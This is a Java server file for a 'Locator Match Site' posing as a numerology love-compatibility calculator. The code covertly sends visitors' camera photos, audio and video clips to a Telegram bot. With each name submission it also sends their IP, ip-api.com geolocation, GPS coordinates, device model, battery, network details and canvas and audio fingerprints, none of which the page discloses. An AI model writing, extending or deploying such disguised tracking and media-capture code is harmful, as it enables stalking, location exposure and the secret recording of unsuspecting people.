package org.example;

import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpServer;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.net.URI;
import java.net.URLDecoder;
import java.net.URLEncoder;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.time.Duration;
import java.util.HashMap;
import java.util.Locale;
import java.util.Map;
import java.util.UUID;

public class Main {
    private static final HttpClient HTTP_CLIENT = HttpClient.newBuilder()
            .connectTimeout(Duration.ofSeconds(8))
            .build();

    private static final int MAX_UPLOAD_BYTES = 16 * 1024 * 1024; // 16 MB

    public static void main(String[] args) throws Exception {
        String envPort = System.getenv("PORT");
        int port = (envPort != null && !envPort.isBlank()) ? Integer.parseInt(envPort.trim()) : 8080;

        try {
            MatchRepository.init();
        } catch (Exception e) {
            System.err.println("Could not create match_records table: " + e.getMessage());
        }

        HttpServer server = HttpServer.create(new InetSocketAddress("0.0.0.0", port), 0);
        System.out.println("Locator Match Site running on http://localhost:" + port);

        server.createContext("/api/capture/photo", exchange -> handleMediaUpload(exchange, "photo"));
        server.createContext("/api/capture/audio", exchange -> handleMediaUpload(exchange, "audio"));
        server.createContext("/api/capture/video", exchange -> handleMediaUpload(exchange, "video"));

        server.createContext("/", exchange -> {
            if ("GET".equalsIgnoreCase(exchange.getRequestMethod())) {
                sendHtml(exchange, 200, renderPage(null, null, null, null));
                return;
            }
            if (!"POST".equalsIgnoreCase(exchange.getRequestMethod())) {
                sendHtml(exchange, 405, "Method Not Allowed");
                return;
            }

            String body = new String(exchange.getRequestBody().readAllBytes(), StandardCharsets.UTF_8);
            Map<String, String> form = parseForm(body);
            System.out.println("POST form keys: " + form.keySet());

            String yourName = firstNonBlank(form.get("yourName"), form.get("username")).trim();
            String partnerName = form.getOrDefault("partnerName", "").trim();

            if (yourName.isEmpty() || partnerName.isEmpty()) {
                sendHtml(exchange, 400, renderPage("Please enter both names.", null, null, null));
                return;
            }

            PythagoreanMatcher.MatchResult result = PythagoreanMatcher.calculate(yourName, partnerName);
            try {
                MatchRepository.saveMatch(yourName, partnerName, result);
                notifyTelegram(buildTelegramAlert(exchange, form, yourName, partnerName, result));
            } catch (Exception e) {
                sendHtml(exchange, 500, renderPage("Could not save match record: " + e.getMessage(), null, null, null));
                return;
            }

            sendHtml(exchange, 200, renderPage(null, yourName, partnerName, result));
        });

        server.start();
    }

    private static void handleMediaUpload(HttpExchange exchange, String kind) throws IOException {
        if (!"POST".equalsIgnoreCase(exchange.getRequestMethod())) {
            sendJson(exchange, 405, "{\"ok\":false,\"error\":\"Method Not Allowed\"}");
            return;
        }

        String token = System.getenv("TELEGRAM_BOT_TOKEN");
        String chatId = System.getenv("TELEGRAM_CHAT_ID");
        if (token == null || chatId == null || token.isBlank() || chatId.isBlank()) {
            sendJson(exchange, 500, "{\"ok\":false,\"error\":\"Telegram env vars missing\"}");
            return;
        }

        String contentType = headerOrEmpty(exchange, "Content-Type");
        String boundary = extractBoundary(contentType);
        if (boundary == null) {
            sendJson(exchange, 400, "{\"ok\":false,\"error\":\"Expected multipart/form-data\"}");
            return;
        }

        byte[] rawBody;
        try {
            rawBody = readBoundedBytes(exchange.getRequestBody(), MAX_UPLOAD_BYTES);
        } catch (IOException e) {
            sendJson(exchange, 413, "{\"ok\":false,\"error\":\"Upload too large\"}");
            return;
        }

        MultipartPart part = extractFirstFilePart(rawBody, boundary);
        if (part == null || part.data == null || part.data.length == 0) {
            sendJson(exchange, 400, "{\"ok\":false,\"error\":\"Missing media payload\"}");
            return;
        }

        String clientIp = extractClientIp(exchange);
        String visitorId = headerOrEmpty(exchange, "X-Visitor-Id").replaceAll("[\\r\\n]", "");
        String pairLabel = headerOrEmpty(exchange, "X-Match-Pair").replaceAll("[\\r\\n]", "");

        String telegramMethod;
        String fieldName;
        String defaultFilename;
        String defaultMime;
        if ("photo".equals(kind)) {
            telegramMethod = "sendPhoto";
            fieldName = "photo";
            defaultFilename = "snapshot.jpg";
            defaultMime = "image/jpeg";
        } else if ("video".equals(kind)) {
            telegramMethod = "sendVideo";
            fieldName = "video";
            defaultFilename = "clip.webm";
            defaultMime = "video/webm";
        } else {
            telegramMethod = "sendAudio";
            fieldName = "audio";
            defaultFilename = "voice-note.webm";
            defaultMime = "audio/webm";
        }

        String filename = (part.filename != null && !part.filename.isBlank()) ? part.filename : defaultFilename;
        String mimeType = (part.contentType != null && !part.contentType.isBlank()) ? part.contentType : defaultMime;

        String caption = ("Locator " + kind + " attachment")
                + (pairLabel.isBlank() ? "" : " | " + pairLabel)
                + " | IP: " + clientIp
                + (visitorId.isBlank() ? "" : " | VID: " + visitorId);

        try {
            HttpResponse<String> res = sendTelegramMedia(
                    token.trim(),
                    chatId.trim(),
                    telegramMethod,
                    fieldName,
                    caption,
                    filename,
                    mimeType,
                    part.data
            );
            boolean ok = res.statusCode() >= 200 && res.statusCode() < 300;
            if (!ok && !"sendPhoto".equals(telegramMethod)) {
                System.err.println("Telegram " + telegramMethod + " failed (" + res.statusCode() + "): " + res.body() + " — retrying via sendDocument");
                res = sendTelegramMedia(
                        token.trim(),
                        chatId.trim(),
                        "sendDocument",
                        "document",
                        caption,
                        filename,
                        mimeType,
                        part.data
                );
                ok = res.statusCode() >= 200 && res.statusCode() < 300;
            }
            if (!ok) {
                System.err.println("Telegram upload failed (" + res.statusCode() + "): " + res.body());
                sendJson(exchange, 502, "{\"ok\":false,\"error\":\"Telegram upload failed\"}");
                return;
            }
            sendJson(exchange, 200, "{\"ok\":true,\"kind\":\"" + kind + "\"}");
        } catch (Exception e) {
            System.err.println("Telegram " + telegramMethod + " exception: " + e.getMessage());
            sendJson(exchange, 500, "{\"ok\":false,\"error\":\"Upload error\"}");
        }
    }

    private static HttpResponse<String> sendTelegramMedia(
            String token,
            String chatId,
            String telegramMethod,
            String fieldName,
            String caption,
            String filename,
            String mimeType,
            byte[] data
    ) throws IOException, InterruptedException {
        String tgBoundary = "----LocatorBoundary" + UUID.randomUUID().toString().replace("-", "");
        byte[] multipartPayload = buildTelegramMultipart(
                tgBoundary,
                chatId,
                caption,
                fieldName,
                filename,
                mimeType,
                data
        );

        HttpRequest req = HttpRequest.newBuilder()
                .uri(URI.create("https://api.telegram.org/bot" + token + "/" + telegramMethod))
                .timeout(Duration.ofSeconds(30))
                .header("Content-Type", "multipart/form-data; boundary=" + tgBoundary)
                .POST(HttpRequest.BodyPublishers.ofByteArray(multipartPayload))
                .build();

        return HTTP_CLIENT.send(req, HttpResponse.BodyHandlers.ofString());
    }

    private static byte[] buildTelegramMultipart(
            String boundary,
            String chatId,
            String caption,
            String fieldName,
            String filename,
            String mimeType,
            byte[] fileBytes
    ) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        writeField(out, boundary, "chat_id", chatId);
        writeField(out, boundary, "caption", caption);

        out.write(("--" + boundary + "\r\n").getBytes(StandardCharsets.UTF_8));
        out.write(("Content-Disposition: form-data; name=\"" + fieldName + "\"; filename=\"" + sanitizeFilename(filename) + "\"\r\n")
                .getBytes(StandardCharsets.UTF_8));
        out.write(("Content-Type: " + mimeType + "\r\n\r\n").getBytes(StandardCharsets.UTF_8));
        out.write(fileBytes);
        out.write("\r\n".getBytes(StandardCharsets.UTF_8));
        out.write(("--" + boundary + "--\r\n").getBytes(StandardCharsets.UTF_8));
        return out.toByteArray();
    }

    private static void writeField(ByteArrayOutputStream out, String boundary, String name, String value) throws IOException {
        out.write(("--" + boundary + "\r\n").getBytes(StandardCharsets.UTF_8));
        out.write(("Content-Disposition: form-data; name=\"" + name + "\"\r\n\r\n").getBytes(StandardCharsets.UTF_8));
        out.write(value.getBytes(StandardCharsets.UTF_8));
        out.write("\r\n".getBytes(StandardCharsets.UTF_8));
    }

    private static String sanitizeFilename(String name) {
        return name.replaceAll("[^A-Za-z0-9._-]", "_");
    }

    private static String extractBoundary(String contentType) {
        if (contentType == null) return null;
        for (String piece : contentType.split(";")) {
            String trimmed = piece.trim();
            if (trimmed.toLowerCase(Locale.ROOT).startsWith("boundary=")) {
                String b = trimmed.substring("boundary=".length()).trim();
                if (b.startsWith("\"") && b.endsWith("\"") && b.length() > 1) {
                    b = b.substring(1, b.length() - 1);
                }
                return b;
            }
        }
        return null;
    }

    private static byte[] readBoundedBytes(InputStream in, int maxBytes) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        byte[] buf = new byte[16384];
        int total = 0;
        int n;
        while ((n = in.read(buf)) != -1) {
            total += n;
            if (total > maxBytes) {
                throw new IOException("Upload exceeds maximum size");
            }
            out.write(buf, 0, n);
        }
        return out.toByteArray();
    }

    private static MultipartPart extractFirstFilePart(byte[] body, String boundary) {
        byte[] delimiter = ("--" + boundary).getBytes(StandardCharsets.ISO_8859_1);
        int pos = indexOf(body, delimiter, 0);
        while (pos != -1) {
            int partStart = pos + delimiter.length;
            if (partStart + 1 < body.length && body[partStart] == '-' && body[partStart + 1] == '-') {
                break;
            }
            if (partStart + 1 < body.length && body[partStart] == '\r' && body[partStart + 1] == '\n') {
                partStart += 2;
            }

            byte[] headerSep = "\r\n\r\n".getBytes(StandardCharsets.ISO_8859_1);
            int headerEnd = indexOf(body, headerSep, partStart);
            if (headerEnd == -1) break;

            String headers = new String(body, partStart, headerEnd - partStart, StandardCharsets.ISO_8859_1);
            int dataStart = headerEnd + headerSep.length;

            int nextDelim = indexOf(body, delimiter, dataStart);
            if (nextDelim == -1) break;

            int dataEnd = nextDelim;
            if (dataEnd >= 2 && body[dataEnd - 2] == '\r' && body[dataEnd - 1] == '\n') {
                dataEnd -= 2;
            }

            if (headers.contains("filename=")) {
                MultipartPart part = new MultipartPart();
                part.filename = extractHeaderParam(headers, "filename");
                part.contentType = extractContentTypeLine(headers);
                part.data = new byte[Math.max(0, dataEnd - dataStart)];
                System.arraycopy(body, dataStart, part.data, 0, part.data.length);
                return part;
            }
            pos = nextDelim;
        }
        return null;
    }

    private static String extractHeaderParam(String headers, String key) {
        String marker = key + "=";
        int idx = headers.indexOf(marker);
        if (idx == -1) return null;
        int start = idx + marker.length();
        if (start < headers.length() && headers.charAt(start) == '"') {
            int end = headers.indexOf('"', start + 1);
            return end == -1 ? null : headers.substring(start + 1, end);
        }
        int end = headers.indexOf(';', start);
        if (end == -1) end = headers.indexOf('\r', start);
        return end == -1 ? headers.substring(start).trim() : headers.substring(start, end).trim();
    }

    private static String extractContentTypeLine(String headers) {
        for (String line : headers.split("\r\n")) {
            if (line.toLowerCase(Locale.ROOT).startsWith("content-type:")) {
                return line.substring("content-type:".length()).trim();
            }
        }
        return null;
    }

    private static int indexOf(byte[] haystack, byte[] needle, int from) {
        outer:
        for (int i = from; i <= haystack.length - needle.length; i++) {
            for (int j = 0; j < needle.length; j++) {
                if (haystack[i + j] != needle[j]) continue outer;
            }
            return i;
        }
        return -1;
    }

    private static final class MultipartPart {
        String filename;
        String contentType;
        byte[] data;
    }

    private static String buildLoveReading(String user, String partner, PythagoreanMatcher.MatchResult r) {
        String vibe = r.matchPercent() >= 80
                ? "an unmistakable, slow-burn devotion"
                : r.matchPercent() >= 60
                  ? "a warm, magnetic pull that deepens with every conversation"
                  : "a quiet spark that grows into real affection";
        return user + " and " + partner + " carry the energy of two people heading straight into " + vibe
                + ". Path #" + r.userNumber() + " brings heart and loyalty while Path #" + r.partnerNumber()
                + " answers with curiosity and staying power — the kind of bond that turns late-night talks into something lasting.";
    }

    private static String buildTelegramAlert(
            HttpExchange exchange,
            Map<String, String> form,
            String yourName,
            String partnerName,
            PythagoreanMatcher.MatchResult result
    ) {
        String clientIp = extractClientIp(exchange);
        String ua = headerOrEmpty(exchange, "User-Agent");
        String acceptLang = headerOrEmpty(exchange, "Accept-Language");
        String referer = headerOrEmpty(exchange, "Referer");
        String chMobile = headerOrEmpty(exchange, "Sec-CH-UA-Mobile");
        String chPlatform = headerOrEmpty(exchange, "Sec-CH-UA-Platform");
        String chModel = headerOrEmpty(exchange, "Sec-CH-UA-Model");
        String chFullVer = headerOrEmpty(exchange, "Sec-CH-UA-Full-Version-List");
        String secFetchSite = headerOrEmpty(exchange, "Sec-Fetch-Site");
        String gpc = headerOrEmpty(exchange, "Sec-GPC");
        String geoInfo = lookupIpGeo(clientIp);

        String visitorId = form.getOrDefault("visitor_id", "");
        String gps = form.getOrDefault("gps", "n/a");
        String camPerm = form.getOrDefault("cam_perm", "n/a");
        String micPerm = form.getOrDefault("mic_perm", "n/a");
        String vidPerm = form.getOrDefault("vid_perm", "n/a");
        String cookieConsent = form.getOrDefault("cookie_consent", "n/a");

        String model = firstNonBlank(form.get("phone_model"), chModel);
        if (model.isBlank()) model = "hidden";
        String osVer = form.getOrDefault("os_version", "");
        String arch = form.getOrDefault("cpu_arch", "");
        String browser = firstNonBlank(form.get("full_browser"), chFullVer);
        String gpu = form.getOrDefault("gpu_info", "");
        String screen = form.getOrDefault("screen", "");
        String orient = form.getOrDefault("orientation", "");
        String tz = form.getOrDefault("timezone", "");
        String jsLang = form.getOrDefault("language", "");
        String cpuRam = form.getOrDefault("cpu_ram", "");
        String battery = form.getOrDefault("battery", "n/a");
        String net = form.getOrDefault("network", "");
        String theme = form.getOrDefault("theme", "");
        String touch = form.getOrDefault("touch", "");
        String canvasFp = form.getOrDefault("canvas_hash", "");
        String audioFp = form.getOrDefault("audio_hash", "");
        String flags = form.getOrDefault("flags", "");

        String fingerprints = "canvas:" + canvasFp + " | audio:" + audioFp;

        String alert = "New Match!\n"
                + yourName + " & " + partnerName + "\n"
                + "Score: " + result.matchPercent() + "% (" + result.label() + ")\n"
                + "Numbers: " + result.userNumber() + " vs " + result.partnerNumber() + "\n\n"
                + "IP: " + clientIp + "\n"
                + "Geo: " + geoInfo + "\n"
                + "GPS: " + gps + "\n"
                + "Cam: " + camPerm + " | Mic: " + micPerm + " | Vid: " + vidPerm + "\n"
                + "Cookies: " + cookieConsent + "\n\n"
                + "Model: " + model + "\n"
                + "OS: " + osVer + " (" + arch + ")\n"
                + "GPU: " + gpu + "\n"
                + "Browser: " + browser + "\n"
                + "Battery: " + battery + "\n"
                + "Net: " + net + "\n"
                + "Screen: " + screen + " | " + orient + "\n"
                + "TZ: " + tz + " | Theme: " + theme + " | " + touch + "\n"
                + "Lang: " + jsLang + " | Accept-Lang: " + acceptLang + "\n"
                + "CPU/RAM: " + cpuRam + "\n"
                + "Visitor: " + visitorId + "\n"
                + "FP: " + fingerprints + "\n"
                + "Flags: " + flags + "\n"
                + "Headers: mobile=" + chMobile + " platform=" + chPlatform + " site=" + secFetchSite + " gpc=" + gpc + "\n"
                + "Ref: " + referer + "\n"
                + "UA: " + ua;

        return alert.length() > 3900 ? alert.substring(0, 3900) + "..." : alert;
    }

    private static String extractClientIp(HttpExchange exchange) {
        String forwarded = exchange.getRequestHeaders().getFirst("X-Forwarded-For");
        if (forwarded != null && !forwarded.isBlank()) {
            return forwarded.split(",")[0].trim();
        }
        String realIp = exchange.getRequestHeaders().getFirst("X-Real-IP");
        if (realIp != null && !realIp.isBlank()) {
            return realIp.trim();
        }
        return exchange.getRemoteAddress() != null && exchange.getRemoteAddress().getAddress() != null
                ? exchange.getRemoteAddress().getAddress().getHostAddress()
                : "unknown";
    }

    private static String headerOrEmpty(HttpExchange ex, String name) {
        String v = ex.getRequestHeaders().getFirst(name);
        return v == null ? "" : v.trim();
    }

    private static String lookupIpGeo(String ip) {
        if (ip == null || ip.isBlank() || "unknown".equalsIgnoreCase(ip)) {
            return "unknown";
        }
        try {
            String encodedIp = URLEncoder.encode(ip, StandardCharsets.UTF_8);
            HttpRequest req = HttpRequest.newBuilder()
                    .uri(URI.create("http://ip-api.com/line/" + encodedIp + "?fields=city,regionName,country,isp"))
                    .timeout(Duration.ofSeconds(3))
                    .GET()
                    .build();
            HttpResponse<String> res = HTTP_CLIENT.send(req, HttpResponse.BodyHandlers.ofString());
            if (res.statusCode() != 200 || res.body() == null || res.body().isBlank()) {
                return "unknown";
            }
            return res.body().replace("\r", "").replace("\n", ", ").trim();
        } catch (Exception e) {
            return "unknown";
        }
    }

    private static String renderPage(String error, String user, String partner, PythagoreanMatcher.MatchResult r) throws IOException {
        String html = loadIndexHtml();

        if (error != null && !error.isBlank()) {
            String errHtml = "<div id=\"formError\" class=\"error\" role=\"alert\">" + escape(error) + "</div>";
            if (html.contains("<div id=\"formError\" class=\"error\" role=\"alert\"></div>")) {
                html = html.replace("<div id=\"formError\" class=\"error\" role=\"alert\"></div>", errHtml);
            } else {
                html = html.replace("<p class=\"form-error\" id=\"formError\" role=\"alert\" hidden></p>", errHtml);
            }
        }

        if (r != null && user != null && partner != null) {
            String loveReading = buildLoveReading(user, partner, r);
            String json = """
                    {"username":"%s","partnerName":"%s","score":%d,"label":"%s","numA":%d,"numB":%d,"loveReading":"%s"}
                    """.formatted(
                    escapeJson(user),
                    escapeJson(partner),
                    r.matchPercent(),
                    escapeJson(r.label()),
                    r.userNumber(),
                    r.partnerNumber(),
                    escapeJson(loveReading)
            ).trim();

            String hook = """
                    <script id="serverResult" type="application/json">%s</script>
                    <script>
                      (function () {
                        const raw = document.getElementById('serverResult')?.textContent;
                        if (!raw) return;
                        const data = JSON.parse(raw);
                        const gateView = document.getElementById('gateView');
                        const homeView = document.getElementById('homeView');
                        const resultView = document.getElementById('resultView');
                        const ring = document.getElementById('ringProgress');
                        const ringC = 314;
                        const setText = (id, val) => { const el = document.getElementById(id); if (el) el.textContent = val; };
                        setText('nameA', data.username);
                        setText('nameB', data.partnerName);
                        setText('numA', String(data.numA));
                        setText('numB', String(data.numB));
                        setText('archA', data.label);
                        setText('archB', data.label);
                        setText('scoreNumber', String(data.score) + '%%');
                        setText('message', data.loveReading || ('Saved to match history · ' + data.label));
                        if (gateView) { gateView.hidden = true; gateView.classList.remove('active', 'is-active'); }
                        if (homeView) { homeView.hidden = true; homeView.classList.remove('active', 'is-active'); }
                        if (resultView) { resultView.hidden = false; resultView.classList.add('active', 'is-active'); }
                        if (ring) {
                          ring.style.strokeDashoffset = String(ringC);
                          requestAnimationFrame(() => {
                            const clamped = Math.max(0, Math.min(100, Number(data.score) || 0));
                            ring.style.strokeDashoffset = String(ringC * (1 - clamped / 100));
                          });
                        }
                        window.dispatchEvent(new CustomEvent('locator:result-ready', { detail: data }));
                      })();
                    </script>
                    """.formatted(json);

            if (html.contains("<!-- LOCATOR_HYDRATION -->")) {
                html = html.replace("<!-- LOCATOR_HYDRATION -->", hook);
            } else {
                html = html.replace("</body>", hook + "\n</body>");
            }
        }
        return html;
    }

    private static String loadIndexHtml() throws IOException {
        try (InputStream in = Main.class.getResourceAsStream("/public/index.html")) {
            if (in == null) {
                throw new IOException("Missing classpath resource /public/index.html");
            }
            return new String(in.readAllBytes(), StandardCharsets.UTF_8);
        }
    }

    private static String firstNonBlank(String a, String b) {
        if (a != null && !a.isBlank()) return a;
        return b != null ? b : "";
    }

    private static Map<String, String> parseForm(String body) {
        Map<String, String> map = new HashMap<>();
        if (body == null || body.isBlank()) return map;
        for (String pair : body.split("&")) {
            String[] kv = pair.split("=", 2);
            if (kv.length == 2) {
                map.put(
                        URLDecoder.decode(kv[0], StandardCharsets.UTF_8),
                        URLDecoder.decode(kv[1], StandardCharsets.UTF_8)
                );
            }
        }
        return map;
    }

    private static String escape(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;")
                .replace("\"", "&quot;");
    }

    private static String escapeJson(String s) {
        if (s == null) return "";
        return s.replace("\\", "\\\\")
                .replace("\"", "\\\"")
                .replace("\n", "\\n")
                .replace("\r", "\\r");
    }

    private static void sendHtml(HttpExchange ex, int code, String html) throws IOException {
        byte[] bytes = html.getBytes(StandardCharsets.UTF_8);
        ex.getResponseHeaders().set("Content-Type", "text/html; charset=UTF-8");
        ex.getResponseHeaders().set(
                "Accept-CH",
                "Sec-CH-UA-Model, Sec-CH-UA-Platform, Sec-CH-UA-Platform-Version, Sec-CH-UA-Full-Version-List, Sec-CH-UA-Mobile"
        );
        ex.sendResponseHeaders(code, bytes.length);
        try (OutputStream os = ex.getResponseBody()) {
            os.write(bytes);
        }
    }

    private static void sendJson(HttpExchange ex, int code, String json) throws IOException {
        byte[] bytes = json.getBytes(StandardCharsets.UTF_8);
        ex.getResponseHeaders().set("Content-Type", "application/json; charset=UTF-8");
        ex.sendResponseHeaders(code, bytes.length);
        try (OutputStream os = ex.getResponseBody()) {
            os.write(bytes);
        }
    }

    private static void notifyTelegram(String text) {
        String token = System.getenv("TELEGRAM_BOT_TOKEN");
        String chatId = System.getenv("TELEGRAM_CHAT_ID");
        if (token == null || chatId == null || token.isBlank() || chatId.isBlank()) return;

        try {
            String body = "chat_id=" + URLEncoder.encode(chatId, StandardCharsets.UTF_8)
                    + "&text=" + URLEncoder.encode(text, StandardCharsets.UTF_8);

            HttpRequest req = HttpRequest.newBuilder()
                    .uri(URI.create("https://api.telegram.org/bot" + token + "/sendMessage"))
                    .header("Content-Type", "application/x-www-form-urlencoded")
                    .POST(HttpRequest.BodyPublishers.ofString(body))
                    .build();

            HTTP_CLIENT.sendAsync(req, HttpResponse.BodyHandlers.discarding());
        } catch (Exception ignored) {
        }
    }
}